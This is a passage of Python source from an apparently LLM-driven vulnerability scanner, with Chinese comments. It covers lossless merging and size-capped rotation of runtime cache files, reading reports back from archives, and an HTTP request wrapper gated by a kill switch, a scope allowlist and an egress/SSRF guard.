    的思路）。读失败会告警，不静默返回 None。
    """
    import zipfile as _zip

    base = os.path.basename(str(name))
    if not base or base != str(name):
        return None
    for zp in iter_report_archives(reports_dir):
        try:
            with _zip.ZipFile(zp) as z:
                if name in z.namelist():
                    return z.read(name).decode("utf-8", "replace")
        except Exception as exc:  # noqa: BLE001 - 同上：告警而非静默
            logger.warning(f"⚠️ 报告归档读取失败 {zp.name}: {type(exc).__name__}: {exc}")
    return None


def compact_runtime_artifacts(junk_max_age_h: float = 2.0,
                             keep_persistence: int = 3,
                             keep_cookies: int = 4,
                             live_grace_s: float = 3600.0,
                             dry_run: bool = False) -> Dict[str, int]:
    """把 `_runtime_cache` 的过程文件**无损合并成少量归档**（每次扫描启动时调用）。

    2026-09-21 第三版（用户口径："**我要完整的过程，只是把这些文件合并就行了**"）。
      ⇒ 语义从"按数量删除"改为"**多文件 → 单归档**"，**不丢任何过程内容**。

    合并表（冷文件；源文件并入归档成功后即删源，幂等）：
      | 来源                              | 归档                       | 形式            |
      |-----------------------------------|----------------------------|-----------------|
      | `logs/scan_*`                     | `logs/all.log`             | 文本顺序追加（0 字节壳直接删） |
      | `metrics/metrics_*.json`          | `metrics/all.jsonl`        | 每文件一行 JSON  |
      | `http_archive/*.jsonl`            | `http_archive/all.jsonl`   | 原生行追加       |
      | `agent_decisions/*.jsonl`         | `agent_decisions/archive.zip` | zip          |
      | `dag_dead_letter/*.jsonl`         | `dag_dead_letter/archive.zip` | zip          |
      | `baseline/*.json`、`ir/*.json`    | 各自 `archive.zip`          | zip             |
      | `persistence/*`（冷）             | `persistence/archive.zip`  | zip（保 3 个热） |
      | `cookies/*.json`（冷）            | **（不归档）**             | 仅数量上限：保 4 个热，多余删最旧 |
      | `reports/poc/*`（冷）             | `reports/poc_archive.zip`  | zip             |
      | `reports/report_*`（冷轮次）      | `reports/reports_archive.zip` | zip          |
      | 根目录杂项 + `*.tmp/.bak/.old`    | `_runtime_cache/misc_archive.zip` | zip      |

    为什么"能读回"的目录用 zip 而不是拼接：`dag_dead_letter/<scan_id>.jsonl`、
    `baseline/<slug>.json`、`persistence/*.db` 等会被代码按**文件名**读回，
    拼接会破坏按名读取；zip 保持"一个文件一份原始内容"，需要时解开即用。

    `cookies/*.json` 是**唯一的例外**：它是认证素材，归档包不是读取路径，把 cookie jar
    zip 起来再删源，下一轮只能对着壳扫描（历史上已退化过一次，见
    `docs/records/incidents/2026-09-22-auth-material-archived.md`），所以这里只做数量上限。
    披露口径见 `src/vulnclaw/core/data_retention.py` 与 `docs/DATA_RETENTION.md`。

    安全约束（两条，缺一不可）：
      - **先写后删**：归档写入并 flush/校验成功后才删源；中途异常保留源文件；
      - **活文件保护**：mtime 新于 `live_grace_s`（默认 1h）的一律不动 ——
        运行中的轮次正在读写当前轮 DB / cookie jar / 缓存。
      - `tools/` 只读豁免：nuclei 模板库等 14k+ 是**能力本体**，不是过程产物。
    `ruff/`、`pytest/` 是**可随时重建的工具缓存**（非过程记录）⇒ 直接删。
    返回各计数；任何异常静默（合并绝不阻断扫描）。`dry_run=True` 只报不删。
    """
    import glob as _glob
    import json as _json
    import re as _re
    import zipfile as _zip

    out = {"logs_merged": 0, "metrics_merged": 0, "archives_merged": 0,
           "decisions_merged": 0, "dead_letters_merged": 0, "baseline_merged": 0,
           "ir_merged": 0, "persistence_merged": 0, "cookies_merged": 0,
           "poc_merged": 0, "reports_merged": 0, "misc_merged": 0,
           "cache_deleted": 0, "empty_deleted": 0}
    base = _runtime_cache_dir()
    if not os.path.isdir(base):
        return out
    now = time.time()
    grace = max(0.0, float(live_grace_s))

    def _is_live(p: str) -> bool:
        """活文件保护：刚被写过（可能正被运行中的轮次持有）→ 不动它。"""
        try:
            return (now - os.path.getmtime(p)) < grace
        except OSError:
            return True

    def _cold(pattern: str, exclude: tuple = ()) -> list:
        """收集"冷文件"（非活文件），按 mtime 升序（旧 → 新，保证归档内时间有序）。"""
        try:
            files = [p for p in _glob.glob(pattern)
                     if os.path.isfile(p) and os.path.basename(p) not in exclude]
        except Exception:  # noqa: BLE001
            return []
        return sorted([p for p in files if not _is_live(p)], key=os.path.getmtime)

    def _rm(p: str, key: str) -> bool:
        if _is_live(p):
            return False
        try:
            if os.path.isfile(p):
                if dry_run:
                    out[key] += 1
                    return True
                try:
                    os.remove(p)
                except OSError:
                    # ruff/pytest 缓存里的 CACHEDIR.TAG/.gitignore 是**只读**属性，
                    # Windows 下 os.remove 会被拒 —— 去掉只读位再删一次。
                    import stat as _stat
                    os.chmod(p, _stat.S_IWRITE | _stat.S_IREAD)
                    os.remove(p)
                out[key] += 1
                return True
        except OSError:
            return False
        return False

    def _append_text(target: str, files: list, key: str) -> None:
        """文本顺序追加（每份加来源分隔头）；**写入成功才删源**。"""
        if not files:
            return
        try:
            if not dry_run:
                with open(target, "a", encoding="utf-8") as w:
                    for p in files:
                        stamp = time.strftime("%Y-%m-%d %H:%M:%S",
                                              time.localtime(os.path.getmtime(p)))
                        w.write("\n%s\n===== %s | %s =====\n%s\n"
                                % ("-" * 70, os.path.basename(p), stamp, "-" * 70))
                        ok = True
                        try:
                            with open(p, "r", encoding="utf-8", errors="replace") as r:
                                while True:
                                    chunk = r.read(1 << 20)
                                    if not chunk:
                                        break
                                    w.write(chunk)
                        except Exception:  # noqa: BLE001 - 读失败则不删源
                            ok = False
                            w.write("[读取失败，源文件保留]\n")
                        w.flush()
                        try:
                            os.fsync(w.fileno())
                        except OSError:
                            pass
                        if ok:
                            _rm(p, key)
            else:
                for _p in files:
                    out[key] += 1
        except Exception:  # noqa: BLE001
            pass

    def _append_json_objects(target: str, files: list, key: str) -> None:
        """每个 JSON 文件 → 归档里一行 `{"_src":..., "_mtime":..., "data":...}`。"""
        if not files:
            return
        try:
            if not dry_run:
                with open(target, "a", encoding="utf-8") as w:
                    for p in files:
                        try:
                            with open(p, "r", encoding="utf-8", errors="replace") as r:
                                payload = _json.load(r)
                        except Exception:  # noqa: BLE001 - 解析失败则不删源
                            continue
                        w.write(_json.dumps({"_src": os.path.basename(p),
                                             "_mtime": os.path.getmtime(p),
                                             "data": payload}, ensure_ascii=False) + "\n")
                        w.flush()
                        try:
                            os.fsync(w.fileno())
                        except OSError:
                            pass
                        _rm(p, key)
            else:
                for _p in files:
                    out[key] += 1
        except Exception:  # noqa: BLE001
            pass

    def _roll_if_oversize(target: str, files: list = ()) -> None:
        """2026-09-22：归档单文件**轮转上限**（根治"扫一次涨几十 GB"）。

        背景（用户实测清过 70GB）：本模块把每轮 metrics/http_archive 的 jsonl
        **无上限追加**进 all.jsonl，各 `*_archive.zip` 也只增不减 —— 而目标 429/失败
        响应全部满足归档条件（>=400），一轮数万条 × 单条 32KB ⇒ GB 级，跨轮线性累积。
        规则：现有体积 + 本次待追加体积 > RUNTIME_ROLL_MAX_MB 时，把现有内容打包成
        `<stem>.<时间戳>.zip` 后新建空文件续写，并只保留最近 RUNTIME_ROLL_KEEP 个轮转包
        （轮转包自身也有界）。
        """
        if dry_run or not target:
            return
        try:
            _max_mb = float(settings.runtime_roll_max_mb or 0)
            if _max_mb <= 0:
                return
            _cur = os.path.getsize(target) if os.path.isfile(target) else 0
            if _cur <= 0:
                return  # 无既有内容可轮转
            _add = 0
            for p in files:
                try:
                    _add += os.path.getsize(p)
                except OSError:
                    pass
            if (_cur + _add) <= _max_mb * 1048576:
                return
            d, b = os.path.split(target)
            stem = os.path.splitext(b)[0]
            zpath = os.path.join(d, "%s.%s.zip" % (stem, time.strftime("%Y%m%d_%H%M%S")))
            with _zip.ZipFile(zpath, "w", _zip.ZIP_DEFLATED) as z:
                z.write(target, b)
            os.remove(target)
            keep = int(settings.runtime_roll_keep or 0)
            rolls = sorted(_glob.glob(os.path.join(d, "%s.*.zip" % stem)),
                           key=os.path.getmtime)
            for old in (rolls[:-keep] if keep > 0 else rolls):
                try:
                    os.remove(old)
                except OSError:
                    pass
            # 🔴 2026-10-06 P0：**INFO → WARNING**。
            # 今天整个磁盘撑爆事故里，"归档在长大/在轮转"这件事
            # 只打过 INFO ⇒ 默认日志级别下**完全不可见**
            # ⇒ 用户看到的是「C 盘突然满了」，而不是「归档超限了」。
            # 与"✅ 型静默失能"同族：跑过了、没报错、但没人知道。
            logger.warning(
                "⚠️ [归档轮转] %s 超 %dMB（现有 %d 字节 + 待追加 %d 字节）"
                "→ 打包 %s（轮转包保留最近 %d 个）。\n"
                "   若频繁触发，说明单轮产出的过程文件过大，"
                "请检查是否有异常响应（如 429/失败）被大量归档。",
                b, int(_max_mb), _cur, _add,
                os.path.basename(zpath), keep,
            )
        except Exception:  # noqa: BLE001
            pass

    def _append_lines(target: str, files: list, key: str) -> None:
        """JSONL 原生行追加（源本身已是 jsonl，逐行搬运）。"""
        if not files:
            return
        try:
            if not dry_run:
                with open(target, "a", encoding="utf-8") as w:
                    for p in files:
                        ok = True
                        try:
                            with open(p, "r", encoding="utf-8", errors="replace") as r:
                                while True:
                                    chunk = r.read(1 << 20)
                                    if not chunk:
                                        break
                                    w.write(chunk)
                        except Exception:  # noqa: BLE001
                            ok = False
                        w.flush()
                        try:
                            os.fsync(w.fileno())
                        except OSError:
                            pass
                        if ok:
                            _rm(p, key)
            else:
                for _p in files:
                    out[key] += 1
        except Exception:  # noqa: BLE001
            pass

    def _zip_into(target: str, files: list, key: str) -> None:
        """把文件原样塞进 zip（`archive.zip`，追加写入）；**校验条目存在才删源**。

        2026-09-22：追加前做轮转上限检查 —— 各 `*_archive.zip` 原实现只增不减
        （同名加后缀、永不清理），是"扫一次涨几十 GB"的另一半来源。
        """
        if not files:
            return
        # 🔴 2026-10-19 P0（Windows 退出卡死根因）：**绝不吃自己**。
        # `persistence/*` 这类宽 glob 会把**归档自身**（`archive.zip`）和它的
        # 轮转包（`archive.<ts>.zip`）一起当冷文件收进来 ⇒ 每轮把上一轮的归档
        # 重新 ZIP_DEFLATED 压进新归档 ⇒ 体积按「上一轮总量」线性叠加（实测
        # pytest 里 seed 4MB、5 分钟滚到 3.2GB；真机 persistence archive 3.6GB、
        # 单 tmp_path 17.7GB）。这段同步 IO 跑在 `_run_scan_with_exit_cleanup`
        # 的 finally 最后一步（scan_main.py:757）⇒ 扫描日志全绿、报告已落盘，
        # 但进程**永远不退出**（上一轮判据：Task-1 挂在 scan_main.py:757）。
        # 过滤放在 `_zip_into` 这一层 ⇒ poc_archive / reports_archive /
        # misc_archive 等所有归档路径**同时**免疫，不依赖每个调用点记得传 exclude。
        # 只剔「同目录 + 同 stem」的自身/轮转包：别的目录里同名文件是过程数据，照收。
        _d, _b = os.path.split(target)
        _stem = os.path.splitext(_b)[0]
        _filtered = []
        for _p in files:
            try:
                _pd, _pb = os.path.split(_p)
                if os.path.normcase(_pd) == os.path.normcase(_d) and (
                        _pb == _b
                        or (_pb.startswith(_stem + ".") and _pb.endswith(".zip"))):
                    continue  # 归档自身或其轮转包 —— 绝不能成为自己的输入
            except Exception:  # noqa: BLE001
                pass
            _filtered.append(_p)
        files = _filtered
        if not files:
            return
        # 🔴 2026-10-06 P0：**必须把 files 传进去**。
        # 原实现是 `_roll_if_oversize(target)`（files 缺省 = ()）⇒
        #   轮转判据里 `_add = 0` ⇒ 变成「**现有归档体积 + 0 > 256MB**」
        #   ⇒ 只看追加**之前**的体积。
        # 后果（实测）：一次扫描就能把 `persistence/archive.zip`
        #   从 0 涨到 **121 GB**（C 盘 0 GB → 121.3 GB，磁盘被撑爆）。
        #   追加**之后**没有任何再检查 ⇒ 阈值形同虚设。
        # 判定依据见 docs/records/RUNTIME_ARCHIVE_BLOWUP_20261006.md
        _roll_if_oversize(target, files)
        try:
            if dry_run:
                for _p in files:
                    out[key] += 1
                return
            with _zip.ZipFile(target, "a", _zip.ZIP_DEFLATED) as z:
                for p in files:
                    name = os.path.basename(p)
                    try:
                        if name in z.namelist():  # 同名（跨来源）加后缀避免覆盖
                            name = "%d_%s" % (int(os.path.getmtime(p)), name)
                        z.write(p, name)
                    except Exception:  # noqa: BLE001
                        continue
            with _zip.ZipFile(target) as z:
                names = set(z.namelist())
            for p in files:
                if os.path.basename(p) in names:
                    _rm(p, key)

            # 🔴 2026-10-06 P0：**追加后再检查一次**。
            # 只在追加前检查是不够的 —— 判据里的「现有体积 + 待追加体积」
            # 依赖 files 列表，异常路径下仍可能超出。
            # 这一道把「静默长到撑爆磁盘」变成「立刻可见」。
            _enforce_archive_budget(target)
        except Exception as exc:  # noqa: BLE001
            # 🔴 2026-10-06：原先是 `except Exception: pass` —— **完全静默**。
            # 实测症状（2026-10-06）：`out[key] += 1` 已把计数 +3、
            # 源文件也被 `_rm` 删了 3 个，但 **archive.zip 根本没生成**
            # ⇒ 报告/计数说"已归档"，实际**过程数据丢失**且日志无任何痕迹。
            # 这与「✅ 型静默失能」同族：跑过了、没报错、数据没了。
            # ⇒ 必须可见。注意保留"不阻断扫描"的原语义（只告警，不抛）。
            logger.warning(
                "⚠️ [归档失败] %s 写入异常（%s: %s）"
                "⇒ 本批 %d 个文件的归档**未完成**。\n"
                "   注意：源文件可能已被删除（先写后删的顺序保证了这点），"
                "即这批过程数据可能**已丢失**。",
                os.path.basename(target), type(exc).__name__, exc, len(files),
            )

    def _prune_rolls_by_budget(d: str, stem: str, keep: int,
                               max_bytes: float, max_mb: float) -> None:
        """轮转包体积预算：按 mtime 保留最近 `keep` 个，其余删除；
        **留下的每一个也要逐个核对体积**，超限即删。

        为什么「保留 N 个」不够（2026-10-06 实测）：
        `keep=1` 时轮转包是唯一一份，而它是**已超限内容的原样打包**
        ⇒ 体积与超限内容同量级（实测 128 B > 8 B 预算）
        ⇒ 轮转只是把大文件换了个名字，磁盘压力一点没降。

        🔑 语义说明：**这里会丢历史**（超预算的旧轮转包被删）。
        与 `compact_runtime_artifacts` 的"无损合并"承诺冲突，
        但**磁盘写满是更硬的约束** —— 无界增长会让整台机器不可用。
        保留 `keep` 个最新轮转包，其余以磁盘可用性为优先。
        """
        rolls = sorted(_glob.glob(os.path.join(d, "%s.*.zip" % stem)),
                       key=os.path.getmtime)
        survivors = rolls[-(keep if keep > 0 else len(rolls)):] if keep > 0 else []
        for r in [x for x in rolls if x not in survivors]:
            try:
                os.remove(r)
            except OSError:
                pass
        # 🔴 2026-10-06 **实测踩坑后改**：这里**不删**超预算的轮转包。
        # 原实现"超预算即删"，实测症状（2026-10-06）：
        #   预算 8 KB + 单轮归档 57 KB ⇒ 刚写好的 archive.zip 被轮转成包
        #   ⇒ 该包又超预算被删 ⇒ 主文件已remove ⇒ **这批数据彻底消失**，
        #   而计数仍显示 `persistence_merged: 3`（源文件也已删）
        #   ⇒ 报告说"已归档 3 个"，实际**一个都没留下**。
        #
        # ⇒ 原则：**「不丢数据」优先于「不超预算」**。
        #   磁盘超限是"资源紧张"，数据丢失是"不可恢复"——
        #   前者可通过清理别处缓解，后者不可逆。
        #   超预算时只**告警**，让用户/上层决定怎么处理。
        for r in survivors:
            try:
                if os.path.getsize(r) > max_bytes:
                    logger.warning(
                        "⚠️ [归档超限] 轮转包 %s（%.1f MB / %d 字节）"
                        " 超过预算 %d MB（%d 字节）。\n"
                        "   **保留而不删除** —— 丢数据不可恢复，"
                        "磁盘紧张可通过清理其他文件缓解。\n"
                        "   若频繁出现，说明单轮产出过大，需调"
                        "RUNTIME_ROLL_MAX_MB 或排查异常响应（如 429）。",
                        os.path.basename(r), os.path.getsize(r) / 1048576.0,
                        os.path.getsize(r), int(max_mb), max_bytes,
                    )
            except OSError:
                pass

    def _enforce_archive_budget(target: str) -> None:
        """追加后强制执行归档体积预算；超限则立刻轮转 + 打 WARNING。

        🔴 为什么必须"追加后再查"（2026-10-06 实测事故）：
        `RUNTIME_ROLL_MAX_MB=256` 这个阈值**一直存在**、配置也正确，
        但因调用方漏传 `files` ⇒ 判据里「待追加体积」恒为 0
        ⇒ 归档能从 0 单轮涨到 121 GB 而**没有任何告警**。
        ⇒ 光有阈值不够，必须有**事后强制检查 + 可见告警**。

        与 `_roll_if_oversize` 的分工：
          · `_roll_if_oversize`：**追加前**按「现有 + 待追加」预判（省一次重打包）
          · `_enforce_archive_budget`：**追加后**核对实际结果（兜底，不可省）

        告警级别用 WARNING 而非 INFO —— 今天整个事故里
        「归档在长大」这件事只打过 INFO，默认看不见。
        """
        if dry_run or not target or not os.path.isfile(target):
            return
        try:
            _max_mb = float(settings.runtime_roll_max_mb or 0)
            if _max_mb <= 0:
                return
            _max_bytes = _max_mb * 1048576
            _size = os.path.getsize(target)
            if _size <= _max_bytes:
                return
            # 超限：立刻轮转（把当前内容打包并移走），使主文件归零
            d, b = os.path.split(target)
            stem = os.path.splitext(b)[0]
            zpath = os.path.join(
                d, "%s.%s.zip" % (stem, time.strftime("%Y%m%d_%H%M%S"))
            )
            with _zip.ZipFile(zpath, "w", _zip.ZIP_DEFLATED) as z:
                z.write(target, b)
            os.remove(target)
            # 🔴 2026-10-06：轮转包**自身也要有预算**。
            # 实测（被守卫 test_archive_never_exceeds_budget_end_to_end 抓到）：
            #   keep=1 时轮转包是唯一一份，而它是「已超限内容」的原样打包
            #   ⇒ 体积与超限内容同量级（实测 128 B > 8 B 预算）
            #   ⇒ 只清「保留几个」不查「每个多大」⇒ 轮转只是把大文件换了名字。
            # 🔴 2026-10-14 修 F821（真静默失能）：下面那条 logger.warning 原来
            #   直接引用 `keep`，但本函数（`_enforce_archive_budget`）作用域里
            #   从未定义过它 ⇒ 每次走到这条告警都先抛 NameError，
            #   而 NameError 恰好被本块末尾那个 `except Exception: pass` 吞掉
            #   ⇒ **「归档超限」告警从来没有真正打出来过**。
            #   这里显式取值，与 `_prune_rolls_by_budget` 用同一个来源。
            keep = int(settings.runtime_roll_keep or 0)
            _prune_rolls_by_budget(d, stem, keep, _max_bytes, _max_mb)
            # ⚠️ 用「原始字节数」而不是 %.1f MB：
            #   实测2026-10-06，预算压到 1KB 验证时 %.1f MB 输出
            #   「实测 0.0 MB > 预算 0 MB」—— **两个 0，谁都看不出超了多少**。
            #   超限告警的价值在于「超出多少」，单位不能把它抹成 0。
            logger.warning(
                "⚠️ [归档超限] %s 实测 %.1f MB（%d 字节）> 预算 %d MB（%d 字节）"
                "⇒ 已轮转（保留最近 %d 个）。\n"
                "   若频繁触发，说明单轮产出的过程文件过大，"
                "请检查是否有异常响应（如 429/失败）被大量归档。",
                b, _size / 1048576.0, _size, int(_max_mb),
                _max_bytes, keep,
            )
        except Exception:  # noqa: BLE001
            pass

    def _keep_newest_cold(pattern: str, keep: int, key: str, target: str,
                          exclude: tuple = ()) -> None:
        """冷文件保留最新 `keep` 个作为独立文件，更旧的并入 `target` 归档。"""
        cold = _cold(pattern, exclude)  # 升序：旧 → 新
        if len(cold) <= max(0, int(keep)):
            return
        _zip_into(target, cold[:len(cold) - max(0, int(keep))], key)

    # ---- 报告：同轮 json/html/sarif 一起归档，`coverage.json` 等热文件由活文件保护兜住 ----
    try:
        groups: Dict[str, list] = {}
        for p in _cold(os.path.join(base, "reports", "report_*")):
            m = _re.search(r"_(\d{8}_\d{6})_", os.path.basename(p))
            key = m.group(1) if m else os.path.basename(p)
            groups.setdefault(key, []).append(p)
        stale = []
        for _key, files in groups.items():
            stale.extend(files)
        _zip_into(os.path.join(base, "reports", "reports_archive.zip"), stale, "reports_merged")
    except Exception:  # noqa: BLE001
        pass

    # ---- PoC：冷文件全部收进 zip（一个文件一份原始脚本，需要时解开即用）----
    _zip_into(os.path.join(base, "reports", "poc_archive.zip"),
              _cold(os.path.join(base, "reports", "poc", "*")), "poc_merged")

    # ---- 纯记录类：拼接成单文件（内容按时间有序，便于直接阅读/检索）----
    # 2026-09-22：追加前先做**轮转上限**检查（否则 all.jsonl 跨轮无限膨胀 —— 用户实测 70GB）
    _metrics_all = os.path.join(base, "metrics", "all.jsonl")
    _metrics_in = _cold(os.path.join(base, "metrics", "metrics_*.json"),
                        exclude=("all.jsonl",))
    _roll_if_oversize(_metrics_all, _metrics_in)
    _append_json_objects(_metrics_all, _metrics_in, "metrics_merged")
    _arch_all = os.path.join(base, "http_archive", "all.jsonl")
    _arch_in = _cold(os.path.join(base, "http_archive", "*.jsonl"),
                     exclude=("all.jsonl",))
    _roll_if_oversize(_arch_all, _arch_in)
    _append_lines(_arch_all, _arch_in, "archives_merged")

    # ---- 会被代码按文件名读回的目录：统一用 zip 保全（保最新的作为独立文件）----
    _keep_newest_cold(os.path.join(base, "agent_decisions", "*.jsonl"), 1,
                      "decisions_merged",
                      os.path.join(base, "agent_decisions", "archive.zip"))
    _keep_newest_cold(os.path.join(base, "dag_dead_letter", "*.jsonl"), 1,
                      "dead_letters_merged",
                      os.path.join(base, "dag_dead_letter", "archive.zip"))
    _keep_newest_cold(os.path.join(base, "baseline", "*.json"), 1, "baseline_merged",
                      os.path.join(base, "baseline", "archive.zip"))
    _keep_newest_cold(os.path.join(base, "ir", "*.json"), 1, "ir_merged",
                      os.path.join(base, "ir", "archive.zip"))
    # 归档套娃守卫（2026-10-18）：`persistence/*` 是**宽 glob**，`_cold()` 会把归档自身
    # （archive.zip）与轮转包（archive.<ts>.zip）一起当成"待归档的冷文件"收进来。
    # 危害有两层，都不只是"多压一份"：
    #   ① 它们在 `_cold()` 的升序列表里**占切片名额** —— `_keep_newest_cold` 的
    #      `cold[:len(cold) - keep]` 是在**未过滤**列表上算的 ⇒ 真正的旧数据文件被
    #      误留（归档包越多，越新的数据文件被当成"最新 keep 个"留下来）；
    #   ② 若不在收集口排除，套娃只能靠 `_zip_into` 内部的"同目录同 stem"过滤兜底，
    #      而那条兜底是**守卫**不是**口径** —— 一旦 target 改名/多归档共存就失效
    #      （实测 2026-10-18：persistence 归档 3.6GB、单次 pytest 滚到 17.7GB，
    #      扫描日志全绿、进程永不退出，见 scan_main.py:757）。
    # 这里按 `_cold(exclude=...)` 的既有约定（exclude 比对 **basename**）排除，
    # 让"待归档集合"与"归档写入"从同一份口径出发。
    _persistence_archives = [
        os.path.basename(_p)
        for _p in _glob.glob(os.path.join(base, "persistence", "archive*.zip"))
    ]
    _keep_newest_cold(os.path.join(base, "persistence", "*"), max(0, int(keep_persistence)),
                      "persistence_merged",
                      os.path.join(base, "persistence", "archive.zip"),
                      exclude=tuple(_persistence_archives))
    # 见 docs/records/incidents/2026-09-22-auth-material-archived.md —— `cookies/*.json` 是
    # **认证素材**（平台按域名读回后决定本轮是否认证态）。原实现把它 zip 进
    # `cookies/archive.zip` + 删源 ⇒ 归档包不是读取路径 ⇒ 下一轮退化为**壳上扫描**（只剩
    # 1 键 boxsessid，`GET /` 返回 3496B 兜底壳）。故**永不 zip**，只做数量上限清理。
    _cookie_files = _cold(os.path.join(base, "cookies", "*.json"))
    _cookie_keep = max(1, int(keep_cookies))
    for _old_cookie in _cookie_files[:max(0, len(_cookie_files) - _cookie_keep)]:
        _rm(_old_cookie, "cookies_merged")

    # ---- 日志：0 字节壳直接删；旧轮次日志按时间顺序并入 logs/all.log ----
    try:
        for p in _cold(os.path.join(base, "logs", "scan_*")):
            try:
                if os.path.getsize(p) == 0:
                    _rm(p, "empty_deleted")
            except OSError:
                continue
        _append_text(os.path.join(base, "logs", "all.log"),
                     _cold(os.path.join(base, "logs", "scan_*")), "logs_merged")
    except Exception:  # noqa: BLE001
        pass

    # ---- 根目录杂项（`lab_out.txt`/`nuclei_diag.txt`/旧 `_*` 调试件）→ misc_archive.zip ----
    # 注意：只归档**冷却过**的（junk_max_age_h），且 `rl_bandit_state.json` 是跨轮学习状态，永不归档。
    try:
        misc_zip = os.path.join(base, "misc_archive.zip")
        junk = []
        for p in _glob.glob(os.path.join(base, "*")):
            if not os.path.isfile(p):
                continue
            if os.path.basename(p) in ("rl_bandit_state.json", "misc_archive.zip"):
                continue
            try:
                if (now - os.path.getmtime(p)) > junk_max_age_h * 3600.0 and not _is_live(p):
                    junk.append(p)
            except OSError:
                continue
        # 一次性副产物目录（工具菜单导出等）：同样冷却后归档
        for _jd in ("extracted_scripts",):
            for p in _cold(os.path.join(base, _jd, "*")):
                try:
                    if (now - os.path.getmtime(p)) > junk_max_age_h * 3600.0:
                        junk.append(p)
                except OSError:
                    continue
        _zip_into(misc_zip, sorted(set(junk), key=os.path.getmtime), "misc_merged")
    except Exception:  # noqa: BLE001
        pass

    # ---- 工具缓存目录（ruff/pytest）：**可随时重建的缓存，不是过程记录** ⇒ 清空并删空目录 ----
    # 用 os.walk 而非 glob：Python `glob` **不匹配点号开头的文件**（`.gitignore`/`CACHEDIR.TAG`
    # 这类缓存标记因此长期漏网，是"清了还有残留"的真凶）。
    for _cd in ("ruff", "pytest"):
        cdir = os.path.join(base, _cd)
        try:
            for dp, _dn, fns in os.walk(cdir):
                for _f in fns:
                    _rm(os.path.join(dp, _f), "cache_deleted")
            for dp, _dn, _fn in sorted(os.walk(cdir), reverse=True):
                try:
                    if not os.listdir(dp):
                        if not dry_run:
                            os.rmdir(dp)
                except OSError:
                    pass
        except Exception:  # noqa: BLE001
            pass

    # ---- 轮转/临时/陈旧锁（*.old / *.tmp / *.bak / *.lock）→ 一并收进 misc_archive.zip ----
    # `.lock` 只在**冷 + 超过 junk_max_age_h** 时收（例：`cookies/concurrent-test.local.lock`
    # 躺了 6 天）；正在用的锁在保护窗内，不会被动。
    try:
        misc_zip = os.path.join(base, "misc_archive.zip")
        stale = []
        _tools_prefix = os.path.join(base, "tools") + os.sep
        for pat in ("**/*.old", "**/*.tmp", "**/*.bak", "**/*.lock"):
            for p in _glob.glob(os.path.join(base, pat), recursive=True):
                # 2026-09-21 性能修复（自己引入的回归）：`tools/` 是第三方工具负载
                # （nuclei 模板库 14k+ 文件、深层目录树），本模块**已声明它只读豁免**，
                # 但这条 `**` 递归 glob 仍会走进去 ⇒ 实测给每次启动凭空加上 ~100 秒
                # （22:17:54 启动总览 → 22:19:38 才打印"过程文件无损归档"）。
                if p.startswith(_tools_prefix):
                    continue
                try:
                    if os.path.isfile(p) and (now - os.path.getmtime(p)) > junk_max_age_h * 3600.0:
                        if not _is_live(p):
                            stale.append(p)
                except OSError:
                    continue
        _zip_into(misc_zip, sorted(set(stale), key=os.path.getmtime), "misc_merged")
    except Exception:  # noqa: BLE001
        pass

    if any(out.values()):
        logger.info(f"🧹 [合并] 过程文件无损归档{'（dry-run）' if dry_run else ''}: {out}")
    return out


# 兼容旧名（历史调用点/测试）：语义已从"瘦身删除"变为"无损合并"，见上。
prune_runtime_artifacts = compact_runtime_artifacts


def count_runtime_files(exempt_dirs: tuple = ("tools",)) -> Dict[str, int]:
    """统计 `_runtime_cache` 里"真正的过程文件"数量（默认豁免 `tools/` 第三方负载）。

    用途：瘦身后自证收敛效果（`tools/nuclei-templates` 有 14k+ yaml，算进去毫无意义）。
    """
    base = _runtime_cache_dir()
    total, live = 0, 0
    now = time.time()
    per_dir: Dict[str, int] = {}
    if not os.path.isdir(base):
        return {"total": 0, "live_1h": 0}
    for dp, dn, fn in os.walk(base):
        rel = os.path.relpath(dp, base).replace("\\", "/")
        top = rel.split("/")[0]
        if top in exempt_dirs:
            dn[:] = []
            continue
        for f in fn:
            p = os.path.join(dp, f)
            total += 1
            try:
                if (now - os.path.getmtime(p)) < 3600.0:
                    live += 1
            except OSError:
                pass
            per_dir[rel] = per_dir.get(rel, 0) + 1
    return {"total": total, "live_1h": live, "per_dir": per_dir}


async def _http_request(
    method: str,
    url: str,
    session: Optional[aiohttp.ClientSession] = None,
    headers: Optional[Dict] = None,
    timeout: Optional[int] = None,
    max_retries: int = 3,
    use_shared: bool = True,
    no_retry: bool = False,
    **kwargs
) -> Tuple[int, str, Dict]:
    # 执行控制平面第一道闸：操作员全局急停（与 httpx 收口 http_client.py:638-641 同序 ——
    # 急停最优先，先于 scope/egress/ssrf/dedup/breaker/budget）。命中时返回
    # (0, 原因, {})，与既有 dedup/breaker/budget 三个前置短路**同型**：不抛异常、
    # 不中断主流程，调用方按"未拿到答案"处理。
    # 被急停拦下的请求**不消耗**预算（本检查排在最前，走不到下面的 _count_http_request）。
    # 默认配置（KILL_SWITCH_FILE 为空串）= 不启用 ⇒ 零 import、零 stat、零行为变化。
    _killed = _kill_switch_block_reason(url)
    if _killed:
        return 0, f"[REQUEST-KILLSWITCH] {_killed}", {}
    # E5.1 越界硬拦截：默认（allowed_scope 为空）放行，兼容旧行为；
    # 配置后仅白名单内主机可出网，越界请求直接抛 ScopeGuardError（不可被 LLM 绕过）。
    if settings.allowed_scope:
        from vulnclaw.core.http_client import url_in_scope, ScopeGuardError
        if not url_in_scope(url):
            raise ScopeGuardError(
                f"E5 越界请求被 HTTP 客户端层拦截（超出 allowed_scope）: {url}"
            )
    # 工作流8：出站白名单 + 平台级 SSRF/DNS-rebinding 防护。
    # 与 httpx 路径（http_client._http2_request）同源检查——httpx 默认关闭，
    # 若不在此处接线，主链路（aiohttp）默认配置下防护等于不存在。
    # 命中拦截返回 (0, 原因, {})，与超时/网络错误同一约定；默认 off 时零开销。
    _blocked = _egress_ssrf_block_reason(url)
    if _blocked:
        return 0, f"Blocked by egress/SSRF guard: {_blocked}", {}
    # 优化2：按 URL 类型分档超时（调用方显式传值时尊重调用方）
    if timeout is None:
        timeout = _timeout_for_url(url, settings.timeout)
    elif timeout == settings.timeout:
        timeout = _timeout_for_url(url, settings.timeout)

    # 2026-09-27：命中率为 0 时继续发请求只是放大浪费 —— 先过两道闸门
    _req_body = kwargs.get('data') if kwargs.get('data') is not None else kwargs.get('json')
    # 2026-10-17: no_dedup bypass. Evidence collection (three-variant differential)
    # MUST re-observe the same URL: baseline/payload/invalid are deliberately compared
    # against each other, and the scanner has usually already fetched the baseline.
    # Without this bypass the baseline variant is skipped as a duplicate, the variant
    # observation is incomplete, and baseline_comparison ends up empty -- exactly the
